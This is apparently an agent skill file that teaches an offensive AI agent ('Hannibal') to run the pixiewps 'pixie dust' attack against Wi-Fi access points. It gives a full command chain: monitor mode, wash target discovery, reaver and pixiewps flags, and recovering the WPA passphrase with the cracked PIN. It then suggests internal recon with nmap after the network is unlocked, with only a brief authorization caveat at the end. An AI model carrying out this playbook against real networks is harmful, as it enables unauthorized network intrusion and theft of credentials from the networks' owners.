---
name: pixiewps
description: Use this skill whenever a task involves cracking a Wi-Fi WPS PIN, the "pixie dust" attack, offline recovery of a WPS PIN, exploiting weak WPS random-number generation, deriving a WPA/WPA2 passphrase via WPS, or any use of pixiewps. Trigger on phrases like "run a pixie dust attack", "crack the WPS pin", "is this AP vulnerable to pixie dust", "offline WPS attack", "recover WPS PIN from the handshake", "pixiewps with reaver", or any mention of pixiewps directly — even if the user doesn't name pixiewps explicitly but the task is attacking WPS on a wireless access point. Wireless/monitor-mode capture (reaver/bully) feeds this tool.

---

# Pixiewps

## What It Is

Pixiewps performs the offline "pixie dust" attack: given the cryptographic values exchanged during a single WPS handshake, it brute-forces the WPS PIN locally by exploiting weak/predictable nonce generation (E-S1/E-S2) in vulnerable access-point chipsets. It does **no** wireless I/O itself — it is a fast offline solver fed by a capture tool (reaver or bully).

**Check installed:** `pixiewps --version` (or `pixiewps -h`)
**No root required for pixiewps itself** — it is pure computation. **Root IS required for the capture step** (monitor mode, reaver/bully) that produces its inputs.

---

## How It Works

1. **Capture the handshake** — reaver or bully puts the wireless card in monitor mode and starts a WPS registrar exchange with the target AP, collecting the public keys, hashes, nonce, and AuthKey.
2. **Extract the values** — the capture tool prints (or passes) PKE, PKR, E-Hash1, E-Hash2, AuthKey, and E-Nonce.
3. **Offline brute force** — pixiewps reverses the AP's nonce generation to recover E-S1/E-S2, then computes the correct WPS PIN — instantly on a vulnerable device.
4. **Recover the passphrase** — the cracked PIN is fed back to reaver to retrieve the WPA/WPA2 passphrase.

**Default behavior** (`pixiewps -e … -s … -z … -a … -n …`): runs all applicable attack modes against the supplied values and prints the recovered PIN (and WPA PSK if derivable) if the AP is vulnerable.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `pixiewps <args>`. In practice, let reaver call it automatically (`reaver -K 1`) rather than copying values by hand; use the standalone form only when you already have the handshake values.
- **Privileges:** none for pixiewps. The upstream capture (reaver/bully, monitor mode via airmon-ng) requires root and a capable wireless adapter.
- **Timeouts:** the pixiewps computation is **seconds** (instant on a vulnerable AP). The slow/uncertain part is the upstream WPS handshake capture, which can take from seconds to minutes and may fail if the AP rate-limits or locks WPS.
- **Exit codes:** `0` when it runs to completion. A recovered PIN is reported in the output (`[+] WPS pin:` / `[+] WPA-PSK:`); absence of those lines means the AP's RNG was not vulnerable — **not** a tool error.
- **Nothing found vs failure:** "PIN not found / AP is not vulnerable" with a clean run = the device resists pixie dust (fall back to online WPS brute force or another vector). Malformed/missing input values or a bad mode = a real failure — re-capture the handshake.
- **Cleanup:** none on the target from pixiewps. The capture side may leave the card in monitor mode — return it with `airmon-ng stop <iface>`.
- **Chain output to:** feed the recovered PIN back into reaver (`reaver -p <pin>`) to dump the WPA passphrase; the passphrase then unlocks the network for further internal recon (nmap, etc.). Upstream tools that feed pixiewps: reaver, bully, wash (to find WPS-enabled APs).

---

## Decision Tree — Pick Your Command

| Goal | Command pattern |
|------|----------------|
| Find WPS-enabled APs first | `wash -i <mon-iface>` |
| Let reaver run pixie dust automatically | `reaver -i <mon> -b <BSSID> -c <ch> -K 1` |
| Run pixiewps standalone from captured values | `pixiewps -e <pke> -r <pkr> -s <hash1> -z <hash2> -a <authkey> -n <enonce>` |
| AP needs registrar public key (e.g. RTL819x) | include `-r <pkr>` |
| Try without PKR (small-DH capture) | use `-S` (small Diffie-Hellman keys) |
| Force the full keyspace | add `-f` / `--force` |
| Restrict to a chipset mode | add `--mode <N>` |
| Save the result | add `-o <file>` |
| More detail while solving | add `-v <1-3>` |

---

## Required Inputs

These come from the WPS handshake captured by reaver/bully:

| Flag | Long form | Value |
|------|-----------|-------|
| `-e` | `--pke` | Enrollee public key (PKE) |
| `-s` | `--e-hash1` | Enrollee hash 1 (E-Hash1) |
| `-z` | `--e-hash2` | Enrollee hash 2 (E-Hash2) |
| `-a` | `--authkey` | Authentication session key (AuthKey) |
| `-n` | `--e-nonce` | Enrollee nonce (E-Nonce) |

## Optional Inputs / Tuning

| Flag | Long form | Purpose |
|------|-----------|---------|
| `-r` | `--pkr` | Registrar public key (PKR) — needed for some modes (e.g. RTL819x) |
| `-m` | `--r-nonce` | Registrar nonce (R-Nonce) |
| `-b` | `--e-bssid` | Enrollee BSSID |
| `-S` | `--dh-small` | Use small Diffie-Hellman keys (PKR not required) |
| `-f` | `--force` | Brute-force the full keyspace |
| `--mode <N>` | — | Select attack mode(s) (comma-separated) |
| `-o` | `--output` | Write output to a file |
| `-v` | `--verbosity` | Verbosity level 1–3 |
| `-j` | `--jobs` | Number of parallel threads |
| `-V` | `--version` | Print version |
| `-h` | `--help` | Help |

> Mode numbers map to specific RNG/chipset families (e.g. Ralink/MediaTek, Realtek RTL819x, Broadcom/eCos variants). Exact mode-to-chipset mapping varies by pixiewps version — **confirm with `pixiewps -h`**. Leaving `--mode` unset tries the applicable modes automatically.

---

## Common Commands

```bash
# 1) Enable monitor mode (root)
sudo airmon-ng start wlan0           # creates wlan0mon

# 2) Find WPS-enabled access points
sudo wash -i wlan0mon

# 3) Easiest path — let reaver capture + auto-run pixiewps
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -K 1 -vv

# 4) Standalone pixiewps from values captured by reaver/bully
pixiewps -e <PKE> -r <PKR> -s <E-Hash1> -z <E-Hash2> -a <AuthKey> -n <E-Nonce>

# Without the registrar public key (small-DH capture)
pixiewps -e <PKE> -s <E-Hash1> -z <E-Hash2> -a <AuthKey> -n <E-Nonce> -S

# Force full keyspace, save result
pixiewps -e <PKE> -r <PKR> -s <E-Hash1> -z <E-Hash2> -a <AuthKey> -n <E-Nonce> -f -o pin.txt

# 5) Use the recovered PIN to dump the WPA passphrase
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -p 12345670

# Cleanup — leave monitor mode
sudo airmon-ng stop wlan0mon
```

---

## Caveats

- **Authorization required.** Attacking Wi-Fi you do not own or lack written permission to test is illegal in most jurisdictions. Wireless attacks are easy to attribute to your radio.
- **Only vulnerable APs fall.** Pixie dust works only where the AP's nonce/RNG is weak (commonly older Ralink/Realtek/Broadcom chipsets). Modern/patched APs are immune — fall back to online WPS brute force or another vector.
- **Pixiewps does no wireless I/O.** It only solves; the handshake must be captured first by reaver/bully with a monitor-mode-capable adapter (root).
- **WPS lockout.** Many APs rate-limit or lock WPS after failed attempts; a locked AP prevents the handshake capture entirely. Watch reaver/wash for a locked state.
- **Re-capture on bad input.** Malformed or partial handshake values yield a failure, not a "not vulnerable" result — re-run the capture.
- **Restore the interface.** Return the adapter from monitor mode (`airmon-ng stop`) so normal connectivity resumes. Confirm any unfamiliar flag with `pixiewps -h`.
